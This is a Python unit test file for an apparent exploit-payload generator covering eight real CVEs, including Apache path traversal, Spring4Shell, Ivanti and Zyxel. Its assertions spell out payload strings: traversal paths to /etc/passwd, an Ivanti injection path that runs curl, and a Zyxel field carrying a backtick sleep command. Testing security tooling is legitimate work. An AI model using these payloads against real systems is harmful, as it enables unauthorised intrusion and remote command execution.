import unittest
from cve_payload_generator import CVEPayloadGenerator

class TestCVEPayloadGenerator(unittest.TestCase):

    def setUp(self):
        self.generator = CVEPayloadGenerator()
        self.target_url = "http://example.com"

    def test_get_available_payloads(self):
        """Test that all defined CVEs are listed as available."""
        payloads = self.generator.get_available_payloads()
        expected_payloads = [
            "CVE-2017-7269", "CVE-2020-9484", "CVE-2021-41773",
            "CVE-2021-42013", "CVE-2022-22965", "CVE-2023-38646",
            "CVE-2024-21887", "CVE-2024-23131"
        ]
        self.assertCountEqual(payloads, expected_payloads)

    def test_generate_unsupported_cve(self):
        """Test that an unsupported CVE raises a ValueError."""
        with self.assertRaises(ValueError):
            self.generator.generate("CVE-1999-0001", self.target_url)

    def test_cve_2017_7269_payload(self):
        """Test payload generation for CVE-2017-7269 (IIS 6.0 RCE)."""
        payload = self.generator.generate("CVE-2017-7269", self.target_url)
        self.assertEqual(payload['method'], 'PROPFIND')
        self.assertEqual(payload['path'], '/')
        self.assertTrue(payload['headers']['If'].startswith('<http://example.com/a> ('))
        self.assertIsNone(payload.get('data'))

    def test_cve_2020_9484_payload(self):
        """Test payload generation for CVE-2020-9484 (Tomcat RCE)."""
        payload = self.generator.generate("CVE-2020-9484", self.target_url)
        self.assertEqual(payload['method'], 'GET')
        self.assertTrue(payload['path'].startswith('/%252e%252e'))
        self.assertIsNone(payload.get('headers'))
        self.assertIsNone(payload.get('data'))

    def test_cve_2021_41773_payload(self):
        """Test payload generation for CVE-2021-41773 (Apache Path Traversal)."""
        payload = self.generator.generate("CVE-2021-41773", self.target_url)
        self.assertEqual(payload['method'], 'GET')
        self.assertEqual(payload['path'], '/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd')
        self.assertIsNone(payload.get('headers'))
        self.assertIsNone(payload.get('data'))

    def test_cve_2021_42013_payload(self):
        """Test payload generation for CVE-2021-42013 (Apache Path Traversal)."""
        payload = self.generator.generate("CVE-2021-42013", self.target_url)
        self.assertEqual(payload['method'], 'GET')
        self.assertEqual(payload['path'], '/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd')
        self.assertIsNone(payload.get('headers'))
        self.assertIsNone(payload.get('data'))

    def test_cve_2022_22965_payload(self):
        """Test payload generation for CVE-2022-22965 (Spring4Shell)."""
        payload = self.generator.generate("CVE-2022-22965", self.target_url)
        self.assertEqual(payload['method'], 'POST')
        self.assertEqual(payload['path'], '/')
        self.assertEqual(payload['headers']['Content-Type'], 'application/x-www-form-urlencoded')
        self.assertIn('class.module.classLoader.resources.context.parent.pipeline.first.pattern', payload['data'])

    def test_cve_2023_38646_payload(self):
        """Test payload generation for CVE-2023-38646 (Metabase Pre-Auth RCE)."""
        payload = self.generator.generate("CVE-2023-38646", self.target_url)
        self.assertEqual(payload['method'], 'GET')
        self.assertTrue(payload['path'].startswith('/api/session/properties'))
        self.assertIsNone(payload.get('headers'))
        self.assertIsNone(payload.get('data'))

    def test_cve_2024_21887_payload(self):
        """Test payload generation for CVE-2024-21887 (Ivanti Connect Secure RCE)."""
        payload = self.generator.generate("CVE-2024-21887", self.target_url)
        self.assertEqual(payload['method'], 'POST')
        self.assertEqual(payload['path'], '/api/v1/totp/user-backup-code/../../license/keys-status/%3bcurl%20http%3a//example.com%3b')
        self.assertIsNone(payload.get('headers'))
        self.assertIsNone(payload.get('data'))

    def test_cve_2024_23131_payload(self):
        """Test payload generation for CVE-2024-23131 (Zyxel NAS RCE)."""
        payload = self.generator.generate("CVE-2024-23131", self.target_url)
        self.assertEqual(payload['method'], 'POST')
        self.assertEqual(payload['path'], '/cmd,/simZysh/register_main/setCookie')
        self.assertEqual(payload['data'], {'c1': 'MSV_admin_password', 'c2': 'MSV_admin_user', 'username': '`sleep 5`'})
        self.assertIsNone(payload.get('headers'))

if __name__ == '__main__':
    unittest.main()
